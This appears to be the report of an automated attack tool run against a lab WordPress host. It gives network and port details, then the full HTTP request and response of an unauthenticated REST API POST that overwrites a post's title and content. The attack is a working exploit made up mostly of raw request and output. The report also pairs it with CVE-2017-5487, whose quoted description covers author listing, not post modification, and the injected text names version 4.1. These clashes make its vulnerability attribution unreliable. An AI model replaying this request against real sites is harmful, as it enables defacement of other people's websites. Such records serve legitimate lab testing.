    ● wp-cli : 0.24.1

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: enp0s3
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe03:8672/64

      Interface: enp0s8
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:feda:ee0/64

    Port
    ● 323/udp
    ● 50122/udp
    ● 68/udp(bootpc)
    ● 22/tcp(ssh)
    ● 60672/tcp
    ● 60678/tcp
    ● 3306/tcp(mysql)
    ● 80/tcp(http)

  Attack Method

    HTTP

    Target URL
    http://192.168.177.177/wordpress/index.php/hello-world/

    HTTP Details

      Attack URL
      http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/posts/1/?id=1AAA

      HTTP Method
      post

      Request

        Header
        accept-encoding: gzip;q=1.0,deflate;q=0.6,identity;q=0.3
        accept: /, application/json
        user-agent: Ruby
        content-type: application/x-www-form-urlencoded
        connection: close
        host: 192.168.177.177
        content-length: 79

        Body
        title=Hello+World+CVE-2017-5487&content=Vulnrerability+in+Wordpress+version+4.1

      Response

        Header
        date: Thu, 06 Aug 2020 14:00:51 GMT
        server: Apache/2.4.43 (Unix) PHP/7.1.0
        x-powered-by: PHP/7.1.0
        x-robots-tag: noindex
        link: http://192.168.177.177/wordpress/index.php/wp-json/; rel=”https://api.w.org/”
        x-content-type-options: nosniff
        access-control-expose-headers: X-WP-Total, X-WP-TotalPages
        access-control-allow-headers: Authorization, Content-Type
        allow: POST, PUT, PATCH, DELETE
        content-length: 2007
        connection: close
        content-type: application/json; charset=UTF-8

        Body(JSON)
        {
          “id”: 1,
          “date”: “2020-08-06T13:59:58”,
          “date_gmt”: “2020-08-06T13:59:58”,
          “guid”: {
            “rendered”: “http://192.168.177.177/wordpress/?p=1”,
            “raw”: “http://192.168.177.177/wordpress/?p=1”
          },
          “modified”: “2020-08-06T14:00:51”,
          “modified_gmt”: “2020-08-06T14:00:51”,
          “password”: “”,
          “slug”: “hello-world”,
          “status”: “publish”,
          “type”: “post”,
          “link”: “http://192.168.177.177/wordpress/index.php/2020/08/06/hello-world/”,
          “title”: {
            “raw”: “Hello World CVE-2017-5487”,
            “rendered”: “Hello World CVE-2017-5487”
          },
          “content”: {
            “raw”: “Vulnrerability in Wordpress version 4.1”,
            “rendered”: “<p>Vulnrerability in WordPress version 4.1</p>\n”,
            “protected”: false
          },
          “excerpt”: {
            “raw”: “”,
            “rendered”: “<p>Vulnrerability in WordPress version 4.1</p>\n”,
            “protected”: false
          },
          “author”: 1,
          “featured_media”: 0,
          “comment_status”: “open”,
          “ping_status”: “open”,
          “sticky”: false,
          “template”: “”,
          “format”: “standard”,
          “meta”: [

        ],
          “categories”: [
            1
          ],
          “tags”: [

        ],
          “_links”: {
            “self”: [
              {
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/posts/1”
              }
            ],
            “collection”: [
              {
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/posts”
              }
            ],
            “about”: [
              {
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/types/post”
              }
            ],
            “author”: [
              {
                “embeddable”: true,
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/users/1”
              }
            ],
            “replies”: [
              {
                “embeddable”: true,
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/comments?post=1”
              }
            ],
            “version-history”: [
              {
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/posts/1/revisions”
              }
            ],
            “wp:attachment”: [
              {
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/media?parent=1”
              }
            ],
            “wp:term”: [
              {
                “taxonomy”: “category”,
                “embeddable”: true,
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/categories?post=1”
              },
              {
                “taxonomy”: “post_tag”,
                “embeddable”: true,
                “href”: “http://192.168.177.177/wordpress/index.php/wp-json/wp/v2/tags?post=1”
              }
            ],
            “curies”: [
              {
                “name”: “wp”,
                “href”: “https://api.w.org/{rel}”,
                “templated”: true
              }
            ]
          }
        }

  Vulnerability

    CVE Description
    ┃  wp-includes/rest-api/endpoints/class-wp-rest-users-controller.php in the REST API implementation in WordPress
    ┃  4.7 before 4.7.1 does not properly restrict listings of post authors, which allows remote attackers to
    ┃  obtain sensitive information via a wp-json/wp/v2/users request.

    Affect Software Version(CPE)
    ● cpe:2.3:a:wordpress:wordpress:*:*:*:*:*:*:*:*
```